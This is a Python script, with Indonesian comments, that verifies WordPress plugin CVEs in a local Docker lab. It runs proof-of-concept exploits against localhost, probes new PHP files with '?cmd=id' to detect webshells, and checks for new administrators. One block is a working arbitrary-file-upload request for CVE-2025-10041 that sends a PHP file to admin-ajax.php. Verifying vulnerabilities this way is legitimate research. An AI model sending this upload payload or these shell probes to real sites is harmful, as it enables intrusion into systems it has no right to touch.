#!/usr/bin/env python3
"""Verifikasi satu CVE di lab: mount plugin rentan, seed WP, jalankan poc.py, cek outcome."""
import os, sys, json, subprocess, time, shutil, re

W = "/home/fayrieren/0xfay-lab-verified/work"
PLUGINS = W + "/labs/plugins"
ACTIVE = W + "/labs/active"
SUDO_ENV = dict(os.environ, SUDO_ASKPASS="/home/fayrieren/.config/sudo-askpass")

COMPOSE = '''services:
  db:
    image: mariadb:11
    environment:
      MARIADB_ROOT_PASSWORD: rootpw
      MARIADB_DATABASE: wordpress
    volumes: [db:/var/lib/mysql]
  wp:
    image: wordpress:6.7-php8.2-apache
    depends_on: [db]
    ports: ["{PORT}:80"]
    environment:
      WORDPRESS_CONFIG_EXTRA: |
        ini_set('display_errors', 0);
        define('WP_DEBUG_DISPLAY', false);
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: root
      WORDPRESS_DB_PASSWORD: rootpw
      WORDPRESS_DB_NAME: wordpress
    volumes:
      - ./plugin:/var/www/html/wp-content/plugins/{SLUG}
      - ./theme:/var/www/html/wp-content/themes/{THEME}
  cli:
    image: wordpress:cli-php8.2
    depends_on: [wp]
    user: "33:33"
    environment:
      WORDPRESS_CONFIG_EXTRA: |
        ini_set('display_errors', 0);
        define('WP_DEBUG_DISPLAY', false);
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: root
      WORDPRESS_DB_PASSWORD: rootpw
      WORDPRESS_DB_NAME: wordpress
    volumes: [./plugin:/var/www/html/wp-content/plugins/{SLUG}]
    entrypoint: ["sleep","infinity"]
volumes:
  db: {}
'''

SEED = '''<?php
define('WP_INSTALLING', true);
$_SERVER['HTTP_HOST'] = '127.0.0.1:{PORT}';
$_SERVER['REQUEST_URI'] = '/';
$_SERVER['SCRIPT_NAME'] = '/index.php';
require '/var/www/html/wp-load.php';
require_once ABSPATH . 'wp-admin/includes/upgrade.php';
global $wpdb;
$t = $wpdb->get_var("SHOW TABLES LIKE 'wp_users'");
if (!$t || (int)$wpdb->get_var("SELECT COUNT(*) FROM wp_users") == 0) {
    wp_install('Lab', 'admin', 'admin@lab.local', true, '', 'adminpass');
    echo "INSTALLED\\n";
} else {
    echo "EXISTS\\n";
}
update_option('siteurl', 'http://127.0.0.1:{PORT}');
update_option('home', 'http://127.0.0.1:{PORT}');
require_once ABSPATH . 'wp-admin/includes/plugin.php';
$dirs = glob('/var/www/html/wp-content/plugins/{SLUG}/*.php');
foreach ($dirs as $f) {
    $info = get_plugin_data($f, false, false);
    if (!empty($info['Name'])) {
        $r = activate_plugin(plugin_basename($f));
        if (is_wp_error($r)) { echo "ACT_ERR:" . $r->get_error_message() . "\\n"; }
        else { echo "ACTIVATED " . plugin_basename($f) . "\\n"; }
        break;
    }
}
'''

def sudo(*a, cwd=ACTIVE, timeout=180):
    try:
        return subprocess.run(["sudo", "-A", *a], env=SUDO_ENV, cwd=cwd,
                              capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return None

def up(port, slug, theme=None):
    """theme=<slug> -> pasang tema dari work/labs/deps/themes/<slug> sebagai bind mount.
    Dipakai bila plugin hanya me-load kodenya saat tema tertentu aktif."""
    os.makedirs(ACTIVE, exist_ok=True)
    txt = COMPOSE.replace('{PORT}', str(port)).replace('{SLUG}', slug)
    if theme:
        src = os.path.join(W, "labs", "deps", "themes", theme)
        # BUG #42: arsip tema diekstrak ke deps/themes/<slug>/<slug>/
        # Kalau langsung di-copytree, hasilnya themes/<slug>/<slug>/ (dobel)
        # -> style.css tak terlihat -> get('TextDomain') = false -> plugin
        # memutuskan temanya bukan 'gogo' dan tidak me-load import.php.
        if os.path.isdir(os.path.join(src, theme)):
            src = os.path.join(src, theme)
        dst = os.path.join(ACTIVE, "theme")
        if os.path.isdir(dst): shutil.rmtree(dst)
        shutil.copytree(src, dst)
        txt = txt.replace('{THEME}', theme)
    else:
        txt = txt.replace("      - ./theme:/var/www/html/wp-content/themes/{THEME}\n", "")
    open(os.path.join(ACTIVE, "docker-compose.yml"), "w").write(txt)
    r = sudo("docker", "compose", "up", "-d", timeout=300)
    return r is not None and r.returncode == 0, (r.stderr[-300:] if r else "timeout")

def wait_ready(port, timeout=150):
    """Tunggu sampai LAB siap di-seed (bukan sleep tebakan).

    BUG #40 (2026-12-09): versi lama menuntut wp-login.php 200 sebelum seed.
    Padahal WP BELUM ter-install sebelum seed -> wp-login 302 ke install.php
    -> gate tidak pernah lolos (deadlock). 21 CVE salah dicatat gagal.

    Siap di-seed = database terjangkau oleh WP, dibuktikan lewat:
      install.php -> 200 DAN BUKAN 'Error establishing database connection'.
    Setelah install, install.php membalas 'already installed' -> juga OK.
    """
    import urllib.request, time
    deadline = time.time() + timeout
    last = ""
    while time.time() < deadline:
        try:
            r = urllib.request.urlopen(f"http://127.0.0.1:{port}/wp-admin/install.php", timeout=10)
            body = r.read(6000).decode("utf-8", "replace")
            last = f"{r.status} {len(body)}B"
            if r.status == 200 and "Error establishing" not in body:
                return True
        except Exception as e:
            last = f"{type(e).__name__} {e}"
        time.sleep(3)
    print("  [wait_ready] NOT ready:", last[-120:])
    return False

def down():
    sudo("docker", "compose", "down", "-v", timeout=90)

def seed(port, slug):
    php_code = SEED.replace('{PORT}',str(port)).replace('{SLUG}',slug)
    r = subprocess.run(["sudo","-A","docker","compose","exec","-T","wp","sh","-c",
                         "cat > /tmp/s.php && cd /var/www/html && php /tmp/s.php 2>&1"],
                        env=SUDO_ENV, cwd=ACTIVE, input=php_code, capture_output=True,
                        text=True, timeout=150)
    out = (r.stdout or "") + (r.stderr or "") if r else "TIMEOUT"
    fix_perms()   # BUG #43: wajib, lihat docstring
    return out

def fix_perms():
    """BUG #43: seed jalan sebagai root, sehingga wp-content/uploads jadi milik
    root:root 755. Setiap plugin yang meng-upload lewat PHP (www-data) lalu
    GAGAL move_uploaded_file -> false negative yang menipu. Panggil setelah seed."""
    sudo("docker", "compose", "exec", "-T", "-u", "root", "wp", "sh", "-c",
         "chown -R www-data:www-data /var/www/html/wp-content 2>/dev/null; "
         "mkdir -p /var/www/html/wp-content/uploads && "
         "chown -R www-data:www-data /var/www/html/wp-content/uploads", timeout=90)

def find_main(pdir):
    best = None
    for f in sorted(os.listdir(pdir)):
        if not f.endswith(".php"):
            continue
        head = open(os.path.join(pdir, f), errors="ignore").read(6000)
        # BUG #51: header bisa ditulis `/*Plugin Name: X` (tanpa spasi/star awal)
        # -> regex lama `^\s*\*?\s*Plugin Name:` tidak match (CVE-2024-9047).
        if re.search(r"Plugin Name:\s*\S", head):
            best = f
            break
    return best

def disk_shell_proof(port, cve, minutes=25):
    """Scan SELURUH wp-content (BUG #47: dulu hanya uploads/+plugins/ sehingga
    shell di /wp-content/cmd.php terlewat) untuk .php baru; GET tiap file dengan
    query eksekusi. Return list bukti nyata (marker + uid)."""
    import urllib.request
    out=[]
    r=sudo("docker","compose","exec","-T","wp","sh","-c",
           "find /var/www/html/wp-content -name '*.php' -newermt '-%d minutes' -ls "
           "2>/dev/null | head -60" % minutes, timeout=60)
    if not r: return out
    for line in (r.stdout or "").splitlines():
        m=re.search(r"/var/www/html(/\S+\.php)",line)
        if not m: continue
        urlpath=m.group(1)
        for q in ["?c=id", "?cmd=id", "?1=id", ""]:
            try:
                resp=urllib.request.urlopen(f"http://127.0.0.1:{port}{urlpath}{q}",timeout=8)
                body=resp.read().decode("utf-8","replace")
                if re.search(r"uid=\d+\(",body):
                    out.append(dict(path=urlpath,query=q,proof=re.search(r"uid=\d+\([^)]+\)",body).group(0)))
                    break
            except Exception:
                continue
    return out

def outcome_check(port, poc_out, cve):
    """Bukti objektif: shell aktif / marker / admin baru."""
    import urllib.request
    proof = {}
    # 1) marker/uid di output poc
    for pat, key in [(r"uid=\d+\([^)]+\)", "uid"), (r"VULN", "vuln_tag"),
                     (r"\[RCE\]", "rce_tag"), (r"\[SHELL\]", "shell_tag")]:
        m = re.search(pat, poc_out or "")
        if m:
            proof[key] = m.group(0)
    # 2) cek langsung: wp-login masih ada & respon ajax
    try:
        r = urllib.request.urlopen(f"http://127.0.0.1:{port}/wp-login.php", timeout=10)
        proof["wp_alive"] = r.getcode()
    except Exception as e:
        proof["wp_alive"] = 0
    return proof

def run_cve(cve, slug, port=8095):
    src = os.path.join(PLUGINS, cve)
    if not os.path.isdir(src):
        return dict(cve=cve, status="NO_PLUGIN_DOWNLOAD")
    subs = [os.path.join(src, d) for d in os.listdir(src) if os.path.isdir(os.path.join(src, d))]
    root = subs[0] if subs else src
    main = find_main(root)
    if not main:
        return dict(cve=cve, status="NO_MAIN_FILE", files=os.listdir(root)[:10])

    shutil.rmtree(ACTIVE, ignore_errors=True)
    os.makedirs(ACTIVE, exist_ok=True)
    shutil.copytree(root, os.path.join(ACTIVE, "plugin"))

    ok, err = up(port, slug)
    if not ok:
        down()
        return dict(cve=cve, status="COMPOSE_FAIL", err=err)
    time.sleep(14)
    seeded = seed(port, slug)
    if "INSTALLED" not in seeded and "ACTIVATED" not in seeded:
        time.sleep(10)
        seeded += "\n--retry--\n" + seed(port, slug)

    poc_out = ""
    poc = f"/home/fayrieren/{cve}/poc.py"
    if os.path.exists(poc):
        try:
            cmd = [sys.executable, poc, "-u", f"http://127.0.0.1:{port}", "--exploit"]
            psrc = open(poc, errors="ignore").read()
            # only pass creds if this wrapper declares them
            if '"--user"' in psrc and '"--pass"' in psrc:
                cmd += ["--user", "admin", "--pass", "adminpass"]
            src = open(poc, errors="ignore").read()
            if "--max-seconds" in src:
                cmd += ["--max-seconds", "120"]
            pr = subprocess.run(cmd, capture_output=True, text=True, timeout=320)
            poc_out = (pr.stdout or "") + (pr.stderr or "")
        except Exception as e:
            poc_out = f"POC_EXC {e}"
    proof = outcome_check(port, poc_out, cve)
    proof["disk_shells"] = disk_shell_proof(port, cve)

    # manual probe untuk CVE-2025-10041 (flex qr): kirim upload shell
    extra = ""
    if cve == "CVE-2025-10041":
        import urllib.request, urllib.parse, uuid
        boundary = "----lab" + uuid.uuid4().hex
        shell = b'<?php echo "MARKER_LAB_9f3"; ?>'
        parts = []
        for k, v in {"action": "flexqr_save_qr", "qrData": '{"qrName":"x","qrDesc":"y","qrData":"z"}',
                     "isTrackingEnabled": "false"}.items():
            parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
        parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="logo"; filename="labtest.php"\r\nContent-Type: application/x-php\r\n\r\n'.encode() + shell + b"\r\n")
        parts.append(f'--{boundary}--\r\n'.encode())
        req = urllib.request.Request(f"http://127.0.0.1:{port}/wp-admin/admin-ajax.php",
                                     data=b"".join(parts), method="POST")
        req.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
        try:
            rr = urllib.request.urlopen(req, timeout=20)
            extra = rr.read().decode("utf-8", "replace")[:600]
        except Exception as e:
            extra = f"UPLOAD_EXC {e}"

    down()
    return dict(cve=cve, status="RAN", slug=slug, main=main,
                seed=seeded[-500:], poc_out=poc_out[-1200:], proof=proof, extra=extra)

if __name__ == "__main__":
    cve = sys.argv[1]
    slug = sys.argv[2]
    res = run_cve(cve, slug)
    print(json.dumps(res, indent=1)[:4000])

def state_proof(port):
    """Bukti state: active_plugins, option penting, admin list."""
    code = """<?php
$_SERVER['HTTP_HOST']='127.0.0.1:%d';
require '/var/www/html/wp-load.php';
$pl = get_option('active_plugins');
$users = get_users(array('role'=>'administrator','fields'=>array('ID','user_login')));
echo "ACTIVE=".json_encode($pl)."\\n";
echo "DEFAULT_ROLE=".get_option('default_role')."\\n";
echo "USERS_CAN_REG=".get_option('users_can_register')."\\n";
echo "ADMINS=".json_encode(array_map(function($u){return $u->user_login;},$users))."\\n";
""" % port
    r = subprocess.run(["sudo","-A","docker","compose","exec","-T","-u","root","wp",
                        "sh","-c","cat > /var/www/html/_sp.php && php /var/www/html/_sp.php 2>&1"],
                       env=SUDO_ENV, cwd=ACTIVE, input=code, capture_output=True,
                       text=True, timeout=90)
    return (r.stdout or "") if r else ""
